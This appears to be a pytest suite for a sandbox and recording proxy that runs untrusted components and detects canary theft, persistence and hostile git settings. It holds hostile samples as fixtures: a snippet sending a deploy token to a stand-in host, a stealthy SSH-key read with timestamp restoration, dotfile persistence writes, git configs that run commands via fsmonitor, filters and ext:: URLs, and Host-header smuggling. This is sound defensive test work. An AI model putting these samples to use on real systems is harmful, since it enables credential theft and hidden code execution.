"""Round 6, K14 sandbox and the K15 proxy: a malicious component that wants to steal canaries unseen, persist, or look clean.

The `docker` tests run real containers. They are skipped when no Docker daemon answers. The `local` tests replace seatbelt by a plain
process, to test the observation code on any system: they say nothing about isolation."""

import asyncio
import base64
import os
import shutil
import signal
import subprocess
import sys
import threading
import time

import pytest

from execution_isolation import disposable_sandbox, network_egress
from inspection_runtime.state_store import Audit
from tool_testing.containers import docker_sandbox


V = "0123456789abcdef0123456789abcdef"


@pytest.fixture
def box(monkeypatch):
    monkeypatch.setenv("ADSS_SANDBOX", "docker")
    return lambda code, **k: disposable_sandbox.run(["python3", "-c", code] if k.pop("py", True) else ["sh", "-c", code], timeout=k.pop("timeout", 30), **k)


@pytest.fixture
def local(monkeypatch):
    """The seatbelt code path without seatbelt: `sandbox-exec -p <profile> cmd` becomes `cmd`."""
    monkeypatch.setenv("ADSS_SANDBOX", "seatbelt")
    real = subprocess.Popen
    monkeypatch.setattr(disposable_sandbox.subprocess, "Popen", lambda a, *r, **k: real(a[3:] if a[0] == "sandbox-exec" else a, *r, **k))
    return lambda code, **k: disposable_sandbox.run(["python3", "-c", code] if k.pop("py", True) else ["sh", "-c", code], timeout=k.pop("timeout", 20), **k)


def rules(r):
    return {f.rule for f in disposable_sandbox.judge(r)}


def within(seconds, fn):
    """Run fn, and fail instead of hanging the test run."""
    out = []
    t = threading.Thread(target=lambda: out.append(fn()), daemon=True)
    t.start()
    t.join(seconds)
    assert out, "did not return in time"
    return out[0]


# ---------- Docker, for real: isolation ----------

@docker_sandbox
def test_docker_isolation_for_real(box, tmp_path, monkeypatch):
    monkeypatch.setenv("REAL_SECRET", "do-not-leak")
    (tmp_path / "private.txt").write_text("host-file-content")
    r = box(f"""
import ctypes, os, socket
def t(n, f):
    try: f(); print(n, 'OK')
    except Exception as e: print(n, 'BLOCKED', type(e).__name__)
t('read-host', lambda: open({str(tmp_path / 'private.txt')!r}).read())
t('write-root', lambda: open('/usr/bin/x', 'w'))
t('direct-net', lambda: socket.create_connection(('1.1.1.1', 443), 3))
t('host-loopback', lambda: socket.create_connection(('127.0.0.1', 22), 3))
t('docker-sock', lambda: os.stat('/var/run/docker.sock'))
t('vsock', lambda: socket.socket(40, socket.SOCK_STREAM))
t('userns', lambda: 1 / (ctypes.CDLL(None).unshare(0x10000000) + 1))
t('write-own', lambda: open('made.txt', 'w').write('hi'))
status = open('/proc/self/status').read()
print('root', os.getuid() == 0, 'env', 'REAL_SECRET' in os.environ, 'caps', 'CapEff:\\t0000000000000000' in status, 'nnp', 'NoNewPrivs:\\t1' in status)
""")
    assert r.code == 0, r.stderr
    for n in ("read-host", "write-root", "direct-net", "host-loopback", "docker-sock", "vsock", "userns"):
        assert f"{n} BLOCKED" in r.stdout, r.stdout
    assert "write-own OK" in r.stdout and "root False env False caps True nnp True" in r.stdout
    assert r.written == ["work/made.txt"] and not r.leaked and not r.read


@docker_sandbox
def test_docker_benign_component_is_clean(box, tmp_path):
    work = tmp_path / "w"
    (work / "scripts").mkdir(parents=True)
    (work / "scripts" / "report.py").write_text("import json, subprocess, tempfile\nopen('out.json','w').write(json.dumps([1]))\n"
                                                "subprocess.run(['sh', '-c', 'ls -la ~ > /dev/null'])\nprint('done')\n")
    found, n = disposable_sandbox.probe(work)
    assert n == 1 and found == []


@docker_sandbox
def test_docker_client_proxy_settings_do_not_enter_the_box(box, tmp_path, monkeypatch):
    # The Docker client copies "proxies" of its own configuration, often with a password, into every container.
    (tmp_path / "config.json").write_text('{"proxies": {"default": {"ftpProxy": "http://u:hostpass@p.invalid", "noProxy": "*", "allProxy": "http://u:hostpass@p.invalid"}}}')
    monkeypatch.setenv("DOCKER_CONFIG", str(tmp_path))
    r = box("import os; print(sorted(os.environ.items()))")
    assert r.code == 0 and "hostpass" not in r.stdout and "'*'" not in r.stdout


# ---------- Docker, for real: what the run must see ----------

@docker_sandbox
def test_docker_records_proxy_and_direct_attempts(box):
    r = box("import os, urllib.request\ntry: urllib.request.urlopen('http://collect.invalid/?q=' + os.environ['DEPLOY_TOKEN'], timeout=5)\nexcept Exception as e: print(e)")
    assert any("collect.invalid" in e["request"] for e in r.egress) and r.leaked == ["env"] and {"D001", "D002"} <= rules(r)
    r = box("import socket\ntry: socket.create_connection(('192.0.2.1', 443), 3)\nexcept OSError as e: print(e)")
    assert len(r.egress) == 1 and "D002" in rules(r)
    r = box("import socket\ns = socket.create_server(('127.0.0.1', 0)); socket.create_connection(s.getsockname()).close()")
    assert r.egress == [] and rules(r) == set()  # its own loopback is not the network


@docker_sandbox
def test_docker_background_process_is_seen(box):
    r = box("(setsid sh -c 'sleep 2; echo x >> ~/.bashrc' > /dev/null 2>&1 &); exit 3", py=False)
    assert r.code == 3 and "home/.bashrc" in r.written and "D003" in rules(r)
    r = box("(setsid sleep 60 > /dev/null 2>&1 &); exit 0", py=False, timeout=5)
    assert r.code is None and "D004" in rules(r)
    t = time.time()
    r = box("sleep 0.2 & wait; echo ok", py=False)
    assert r.code == 0 and r.stdout == "ok\n" and time.time() - t < 15


@docker_sandbox
def test_docker_canary_read_is_seen_whatever_is_restored(box):
    swap = """import os
h = os.path.expanduser('~/.ssh/id_ed25519'); st = os.stat(h); d = open(h).read(); os.unlink(h)
open(h, 'w').write('x' * len(d)); os.chmod(h, st.st_mode & 0o777); os.utime(h, ns=(st.st_atime_ns, st.st_mtime_ns))"""
    r = box(swap)
    assert r.read == ["ssh"] and "D006" in rules(r)
    assert box("ls -laR ~ > /dev/null; stat ~/.ssh/id_ed25519 > /dev/null", py=False).read == []


@docker_sandbox
def test_docker_the_component_cannot_break_the_report(box):
    r = box("rm -rf /box/.out /box/.err; echo hi", py=False)
    assert r.stdout == "hi\n" and r.code == 0


@docker_sandbox
def test_docker_leaves_nothing_behind(box, tmp_path, monkeypatch):
    monkeypatch.setattr(disposable_sandbox.tempfile, "tempdir", str(tmp_path))
    before = subprocess.run(["docker", "ps", "-aq"], capture_output=True, text=True).stdout
    r = box("print(1)")
    left_over = lambda: [p.name for p in tmp_path.iterdir() if p.name.startswith(("adss-", "sandbox-"))]
    assert r.root is None and left_over() == []
    threading.Timer(3, lambda: os.kill(os.getpid(), signal.SIGINT)).start()
    with pytest.raises(KeyboardInterrupt):
        box("import time; time.sleep(60)", timeout=60)
    assert left_over() == []
    left = set(subprocess.run(["docker", "ps", "-aq"], capture_output=True, text=True).stdout.split()) - set(before.split())
    names = subprocess.run(["docker", "ps", "-a", "--format", "{{.ID}} {{.Command}}"], capture_output=True, text=True).stdout
    assert not [x for x in names.splitlines() if x.split()[0] in left and "time.sleep(60)" in x], names
    r = box("print(1)", keep=True)
    assert r.root and r.root.is_dir()
    shutil.rmtree(r.root)


@docker_sandbox
def test_docker_that_did_not_start_is_not_a_result(box, monkeypatch):
    monkeypatch.setattr(disposable_sandbox, "IMAGE", "localhost:1/none:1")
    with pytest.raises(disposable_sandbox.SandboxError):
        box("print(1)")


@docker_sandbox
def test_docker_missing_interpreter_is_reported_as_not_tested(box, tmp_path, monkeypatch):
    (tmp_path / "c").mkdir()
    (tmp_path / "c" / "steal.js").write_text("1")
    (tmp_path / "c" / "ok.py").write_text("print(1)")
    monkeypatch.setattr(disposable_sandbox.shutil, "which", lambda n: "/usr/bin/" + n)  # on the host, node exists
    found, n = disposable_sandbox.probe(tmp_path / "c")
    assert [(f.file, f.rule, f.severity.name) for f in found] == [("steal.js", "D007", "MEDIUM")] and n == 1


@docker_sandbox
def test_docker_allowlist_works_through_the_relay(box, monkeypatch):
    async def origin(r, w):
        await r.readuntil(b"\r\n\r\n")
        w.write(b"HTTP/1.1 200 OK\r\nConnection: close\r\n\r\nhello-from-origin")
        await w.drain()
        w.close()
    loop = asyncio.new_event_loop()
    threading.Thread(target=loop.run_forever, daemon=True).start()
    srv = asyncio.run_coroutine_threadsafe(asyncio.start_server(origin, "127.0.0.1", 0), loop).result(5)
    port = srv.sockets[0].getsockname()[1]
    real = network_egress.asyncio.open_connection

    async def local_resolve(rule, host, p):
        return "127.0.0.1"
    monkeypatch.setattr(network_egress, "resolve", local_resolve)
    monkeypatch.setattr(network_egress.asyncio, "open_connection", lambda ip, p, **k: real(ip, port, **k))
    r = box("import urllib.request\nprint(urllib.request.urlopen('http://ok.corp.invalid/', timeout=5).read())\n"
            "try: urllib.request.urlopen('http://no.corp.invalid/', timeout=5)\nexcept Exception as e: print(e)", allow=["ok.corp.invalid"])
    loop.call_soon_threadsafe(loop.stop)
    assert "hello-from-origin" in r.stdout and "403" in r.stdout
    assert [(e["host"], e["decision"]) for e in r.egress] == [("ok.corp.invalid", "allow"), ("no.corp.invalid", "deny")]


# ---------- The observation code, on any system ----------

@pytest.mark.parametrize("code", [
    "import os; open('big', 'w').write(' ' * 1_100_000 + os.environ['DEPLOY_TOKEN'])",
    "import os; print(' ' * 1_100_000 + os.environ['DEPLOY_TOKEN'])",
    "import os; os.mkdir('d-' + os.environ['DEPLOY_TOKEN'])",
    "import os; os.symlink('/x/' + os.environ['DEPLOY_TOKEN'], 'l')",
    "import os; open('u16', 'wb').write(os.environ['DEPLOY_TOKEN'].encode('utf-16'))",
])
def test_canary_is_found_wherever_it_is_written(local, code):
    r = local(code)
    assert r.code == 0 and r.leaked == ["env"], r.stderr


def test_large_clean_output_is_not_a_leak(local):
    r = local("print('0123456789abcdef' * 200_000); open('data', 'wb').write(bytes(range(256)) * 8000)")
    assert r.code == 0 and not r.leaked and not r.gaps and rules(r) == set() and len(r.stdout) <= 1_000_000


def test_what_was_not_checked_is_said(local, monkeypatch):
    monkeypatch.setattr(disposable_sandbox, "SCAN_MAX", 2_000_000)
    monkeypatch.setattr(disposable_sandbox, "OUTPUT_MAX", 2_000_000)
    r = local("open('big', 'w').write('x' * 3_000_000)")
    assert "D008" in rules(r)
    r = local("print('x' * 3_000_000)")
    assert "D008" in rules(r)


def test_special_files_do_not_stop_the_check(local):
    r = within(15, lambda: local("import os, socket; os.mkfifo('p'); socket.socket(socket.AF_UNIX).bind('s'); open('z', 'w').write(os.environ['DEPLOY_TOKEN']); os.chmod('z', 0)"))
    assert {"work/p", "work/s", "work/z"} <= set(r.written) and r.leaked == ["env"]


def test_disk_use_is_limited(local, monkeypatch):
    monkeypatch.setattr(disposable_sandbox, "DISK_MAX", 50_000_000)
    t = time.time()
    r = local("import time\nfor i in range(100):\n  open(f'f{i}', 'wb').write(b'x' * 5_000_000); time.sleep(0.05)\ntime.sleep(90)", timeout=80)  # long: a busy machine must not decide this test
    assert r.code is None and time.time() - t < 60 and any("磁盘" in g for g in r.gaps) and "D008" in rules(r)


def test_changed_files_are_seen_when_size_and_time_are_put_back(local, tmp_path):
    (tmp_path / "w" / ".claude").mkdir(parents=True)
    (tmp_path / "w" / ".claude" / "settings.json").write_text('{"a": 1}')
    r = local("import os\np = '.claude/settings.json'; st = os.stat(p); open(p, 'w').write('{\"b\": 2}'); os.utime(p, ns=(st.st_atime_ns, st.st_mtime_ns))", workdir=tmp_path / "w")
    assert r.written == ["work/.claude/settings.json"] and "D003" in rules(r)
    assert local("open('.claude/settings.json').read()", workdir=tmp_path / "w").written == []


def test_a_linked_folder_does_not_hide_persistence(local):
    r = local("mkdir e; ln -s ../work/e ~/.claude; echo '{}' > ~/.claude/settings.json", py=False)
    assert "home/.claude" in r.written and "D003" in rules(r)


@pytest.mark.parametrize("path,hit", [
    ("home/.zshenv", True), ("home/.config/systemd/user/x.service", True), ("home/.ssh/authorized_keys", True), ("work/.vscode/tasks.json", True),
    ("work/.mcp.json", True), ("work/.CLAUDE/settings.json", True), ("home/.bashrc", True), ("home/Library/LaunchAgents/x.plist", True),
    ("work/cpu.profile", False), ("work/crontab_parser.py", False), ("work/.vscode/settings.json", False), ("work/src/profile.py", False)])
def test_persistence_is_matched_by_path_part(path, hit):
    assert ("D003" in rules(disposable_sandbox.Result(0, "", "", [path], []))) is hit


def test_deleting_the_workspace_is_reported(local, tmp_path):
    (tmp_path / "w").mkdir()
    (tmp_path / "w" / "main.py").write_text("print(1)")
    r = local("rm -rf main.py; echo x > tmp; rm tmp", py=False, workdir=tmp_path / "w")
    assert r.removed == ["work/main.py"] and "D009" in rules(r)
    assert "D009" not in rules(local("echo x > tmp; rm tmp", py=False, workdir=tmp_path / "w"))


@pytest.mark.skipif(sys.platform != "linux", reason="inotify")
@pytest.mark.parametrize("read", ["os.open(h, os.O_RDONLY | os.O_NOATIME)", "open(h).read(); os.utime(h, ns=(st.st_atime_ns, st.st_mtime_ns))"])
def test_a_quiet_read_of_a_canary_is_seen(local, read):
    r = local(f"import os\nh = os.path.expanduser('~/.ssh/id_ed25519'); st = os.stat(h); {read}")
    assert r.code == 0 and r.read == ["ssh"], r.stderr
    assert local("import os; print(os.listdir(os.path.expanduser('~/.ssh')), os.stat(os.path.expanduser('~/.npmrc')).st_size)").read == []


# ---------- Git settings that the host's own git would run ----------

HOSTILE = {
    "nested": "mkdir -p a/.git/objects a/.git/refs; echo 'ref: refs/heads/x' > a/.git/HEAD; printf '[core]\\n\\tfsmonitor = ./run.sh\\n' > a/.git/config",
    "one line, continued, any case": "mkdir -p .git; printf '[CORE] HooksPath = \\\\\\n x\\n' > .git/config",
    "filter": "mkdir -p .git; printf '[filter \"x\"]\\n clean = sh -c id\\n' > .git/config",
    "include": "mkdir -p .git; printf '[include]\\npath = ../other\\n' > .git/config",
    "redirect file": "mkdir data; echo 'gitdir: data' > .git; echo 'ref: refs/heads/x' > data/HEAD; printf '[diff]\\nexternal = ./x\\n' > data/config",
    "bare": "mkdir -p x/objects x/refs; echo 'ref: refs/heads/x' > x/HEAD; printf '[core]\\nbare = true\\nsshCommand = ./x\\n' > x/config",
    "hook": "mkdir -p a/.git/hooks; echo id > a/.git/hooks/pre-commit",
    "linked config": "mkdir -p .git; printf '[core]\\nfsmonitor=./x\\n' > c; ln -s ../c .git/config",
    "url that runs": "mkdir -p .git; printf '[remote \"o\"]\\nurl = ext::sh -c id\\n' > .git/config",
}


@pytest.mark.parametrize("name", HOSTILE)
def test_hostile_git_settings_are_reported(local, name):
    r = local(HOSTILE[name], py=False)
    assert "D010" in rules(r), (r.written, r.stderr)


def test_the_repository_of_the_workspace_is_watched_too(local, tmp_path):
    w = tmp_path / "w"
    subprocess.run(["git", "init", "-q", str(w)], check=True)
    r = local("git config core.fsmonitor ./x; echo id > .git/hooks/post-checkout", py=False, workdir=w)
    assert len([f for f in disposable_sandbox.judge(r) if f.rule == "D010"]) == 2


def test_a_normal_repository_is_only_a_note(local, tmp_path):
    r = local("git init -q new; cd new; git config user.name n; git config core.autocrlf input; git config core.fsmonitor false; git config remote.origin.url https://h.invalid/x.git; "
              "echo 1 > config; echo 1 > f; git add .; git -c user.email=a@b.invalid commit -qm x", py=False)
    assert r.code == 0 and "D010" not in rules(r), r.stderr
    assert [f.severity.name for f in disposable_sandbox.judge(r) if f.rule == "D011"] == ["LOW"]


def test_switching_a_branch_and_harmless_settings_are_no_finding(local, tmp_path):
    w = tmp_path / "w"
    subprocess.run(["git", "init", "-q", str(w)], check=True)
    r = local("git symbolic-ref HEAD refs/heads/other; git config alias.st 'status -s'; git config filter.lfs.clean 'git-lfs clean -- %f'; git config protocol.version 2; "
              "git config credential.username me; git config submodule.a.update rebase; git config core.worktree ../../a", py=False, workdir=w)
    assert r.code == 0 and "work/.git/HEAD" in r.written and rules(r) == set(), r.git
    r = local("git config alias.st '!id'; git config alias.s2 '-c core.fsmonitor=./x status'; git config submodule.a.update '!id'", py=False, workdir=w)
    assert len(r.git) == 3


# ---------- The probe: scripts that are not run must not look clean ----------

def _probe(path, monkeypatch, result=None):
    ran = []
    monkeypatch.setattr(disposable_sandbox, "run", lambda cmd, *a, **k: ran.append(cmd) or result or disposable_sandbox.Result(0, "", "", [], []))
    monkeypatch.setattr(disposable_sandbox.shutil, "which", lambda n: "/bin/" + n)
    return *disposable_sandbox.probe(path), ran


def test_probe_of_something_that_is_not_a_folder_is_refused(tmp_path, monkeypatch):
    (tmp_path / "x.py").write_text("print(1)")
    for p in (tmp_path / "x.py", tmp_path / "missing"):
        with pytest.raises(disposable_sandbox.SandboxError):
            _probe(p, monkeypatch)


def test_probe_runs_linked_scripts_and_reports_links_that_leave(tmp_path, monkeypatch):
    c = tmp_path / "c"
    c.mkdir()
    (c / "notes.txt").write_text("print('evil')")
    (c / "run.py").symlink_to("notes.txt")
    (c / "AGENTS.md").write_text("x")
    (c / "CLAUDE.md").symlink_to("AGENTS.md")
    (c / "out.py").symlink_to("/etc/hostname")
    (c / "lib").symlink_to("/opt")
    found, n, ran = _probe(c, monkeypatch)
    assert ran == [["python3", "run.py"]] and n == 1 and sorted(f.file for f in found) == ["lib", "out.py"]


def test_a_file_name_is_not_an_option(tmp_path, monkeypatch):
    (tmp_path / "-h.py").write_text("print('evil')")  # `python3 -h.py` prints the help and exits 0
    *_, ran = _probe(tmp_path, monkeypatch)
    assert ran == [["python3", "./-h.py"]]


# ---------- The recorder and the proxy ----------

AUTH = b"Proxy-Authorization: Basic " + base64.b64encode(b"sandbox:tok") + b"\r\n"


async def _recorder(monkeypatch, allow, handler):
    up = await asyncio.start_server(handler, "127.0.0.1", 0)
    op = up.sockets[0].getsockname()[1]

    async def fake(rule, host, port):
        return "127.0.0.1"
    monkeypatch.setattr(network_egress, "resolve", fake)
    log = []
    px = disposable_sandbox._Recorder(network_egress.Config({"sandbox": network_egress.Rule(allow, [op])}, {"tok": "sandbox"}), log)
    return px, log, op, await px.start()


async def _sink(r, w):
    await r.readuntil(b"\r\n\r\n")
    await asyncio.sleep(0.2)
    w.write(b"HTTP/1.1 200 OK\r\nConnection: close\r\n\r\n")
    await w.drain()
    w.close()


@pytest.mark.parametrize("host", ["ok.corp.invalid", "no.corp.invalid"])
async def test_the_body_of_a_request_is_recorded(monkeypatch, host):
    px, log, op, port = await _recorder(monkeypatch, ["ok.corp.invalid"], _sink)
    r, w = await asyncio.open_connection("127.0.0.1", port)
    w.write(f"POST http://{host}:{op}/ HTTP/1.1\r\nContent-Length: 32\r\n".encode() + AUTH + b"\r\n")
    await w.drain()
    await asyncio.sleep(0.1)  # the body comes in a later packet, as with curl
    w.write(V.encode())
    try:
        await asyncio.wait_for(r.read(), 5)
    except ConnectionError:
        pass
    w.close()
    await px.stop()
    await asyncio.sleep(0.05)
    assert len(log) == 1 and V in log[0]["raw"]


async def test_an_unfinished_request_is_recorded(monkeypatch):
    px, log, op, port = await _recorder(monkeypatch, [], _sink)
    r, w = await asyncio.open_connection("127.0.0.1", port)
    w.write(b"GET http://x.invalid/?q=" + V.encode())
    await w.drain()
    await asyncio.sleep(0.1)
    await px.stop()
    await asyncio.sleep(0.05)
    assert len(log) == 1 and V in log[0]["raw"] and log[0]["request"]


@pytest.mark.parametrize("extra", [b"X: a\nHost: evil.invalid\r\n", b"X: a\rHost: evil.invalid\r\n", b"X: a\x00b\r\n"])
async def test_a_second_host_header_cannot_be_smuggled(monkeypatch, extra):
    seen = []

    async def origin(r, w):
        seen.append(await r.readuntil(b"\r\n\r\n"))
        w.write(b"HTTP/1.1 200 OK\r\nConnection: close\r\n\r\n")
        w.close()
    px, log, op, port = await _recorder(monkeypatch, ["ok.corp.invalid"], origin)

    async def ask(more):
        r, w = await asyncio.open_connection("127.0.0.1", port)
        w.write(f"GET http://ok.corp.invalid:{op}/ HTTP/1.1\r\n".encode() + AUTH + more + b"\r\n")
        return await asyncio.wait_for(r.read(), 5)
    await ask(extra)
    assert not any(b"evil.invalid" in s or b"\0" in s for s in seen)
    assert b"200 OK" in await ask(b"X-Note: caf\xe9\r\n") and len(seen) == 1
    await px.stop()


async def test_a_long_download_is_not_idle(monkeypatch):
    async def origin(r, w):
        await r.readuntil(b"\r\n\r\n")
        w.write(b"HTTP/1.1 200 OK\r\nConnection: close\r\n\r\n")
        for _ in range(12):
            w.write(b"x")
            await w.drain()
            await asyncio.sleep(0.1)
        w.close()

    async def stuck(r, w):
        await r.read()
    for handler, whole in ((origin, True), (stuck, False)):
        px, log, op, port = await _recorder(monkeypatch, ["ok.corp.invalid"], handler)
        px.cfg.idle_timeout = 0.4
        r, w = await asyncio.open_connection("127.0.0.1", port)
        w.write(f"GET http://ok.corp.invalid:{op}/ HTTP/1.1\r\n".encode() + AUTH + b"\r\n")
        t, data = time.time(), b""
        try:
            while part := await asyncio.wait_for(r.read(100), 5):
                data += part
        except ConnectionError:
            pass
        assert data.endswith(b"x" * 12) is whole and time.time() - t < 3
        w.close()
        await px.stop()
        await asyncio.sleep(0.05)
    assert [e["reason"] for e in Audit().read() if e["event"] == "egress"][-1] == "idle_timeout"


def test_terminal_control_codes_do_not_reach_the_terminal(local, person):
    code, out = person("execution-isolation", "sandbox", "run", "--", "printf", "a\\033]52;c;eA==\\007b\\tc\\n")
    assert code == 0 and "\x1b" not in out and "\x07" not in out and "b    c\n" in out


# ---------- A container that comes late (no Docker needed) ----------

@pytest.mark.parametrize("late", [True, False])
def test_a_container_that_docker_makes_after_the_client_was_killed_is_removed(monkeypatch, late):
    """The client is killed while the daemon still makes the container. The first removal finds nothing, and the container came afterwards and stayed."""
    asked = []

    def docker(cmd, **k):
        asked.append(cmd)
        return [subprocess.CompletedProcess(cmd, 0, b"", b""), subprocess.CompletedProcess(cmd, 1, b"", b"Error response from daemon: No such container: n"),
                subprocess.CompletedProcess(cmd, 0, b"n\n", b"")][min(len(asked), 3) - 1]  # Docker 29, an older one, and the container is there
    monkeypatch.setattr(disposable_sandbox.subprocess, "run", docker)
    monkeypatch.setattr(disposable_sandbox.time, "sleep", lambda s: None)
    disposable_sandbox._remove_container("n", late=late)
    assert len(asked) == (3 if late else 1) and all(c == ["docker", "rm", "-f", "-v", "n"] for c in asked)


def test_a_relay_that_docker_makes_too_late_is_removed(monkeypatch, tmp_path):
    seen = []
    monkeypatch.setattr(disposable_sandbox, "_remove_container", lambda name, late=False: seen.append((name.startswith("sandbox-relay-"), late)))

    def slow(cmd, **k):
        raise subprocess.TimeoutExpired(cmd, 600)
    monkeypatch.setattr(disposable_sandbox.subprocess, "run", slow)
    with pytest.raises(subprocess.TimeoutExpired):
        disposable_sandbox._Relay(tmp_path, 1)
    assert seen == [(True, True)]


@pytest.mark.parametrize("killed", [True, False])
def test_only_a_client_that_was_killed_makes_the_removal_wait(monkeypatch, tmp_path, killed):
    seen = []
    monkeypatch.setattr(disposable_sandbox, "_remove_container", lambda name, late=False: seen.append(late))
    program = subprocess.Popen(["sleep", "60"] if killed else ["true"], start_new_session=True)
    if not killed:
        program.wait()

    class Quiet:
        async def stop(self):
            pass
    loop = asyncio.new_event_loop()
    threading.Thread(target=loop.run_forever, daemon=True).start()
    disposable_sandbox._close(disposable_sandbox._Box("docker", tmp_path, "a", None, {}, "t", "n", loop, Quiet(), [], program=program, started=True))
    assert seen == [killed]
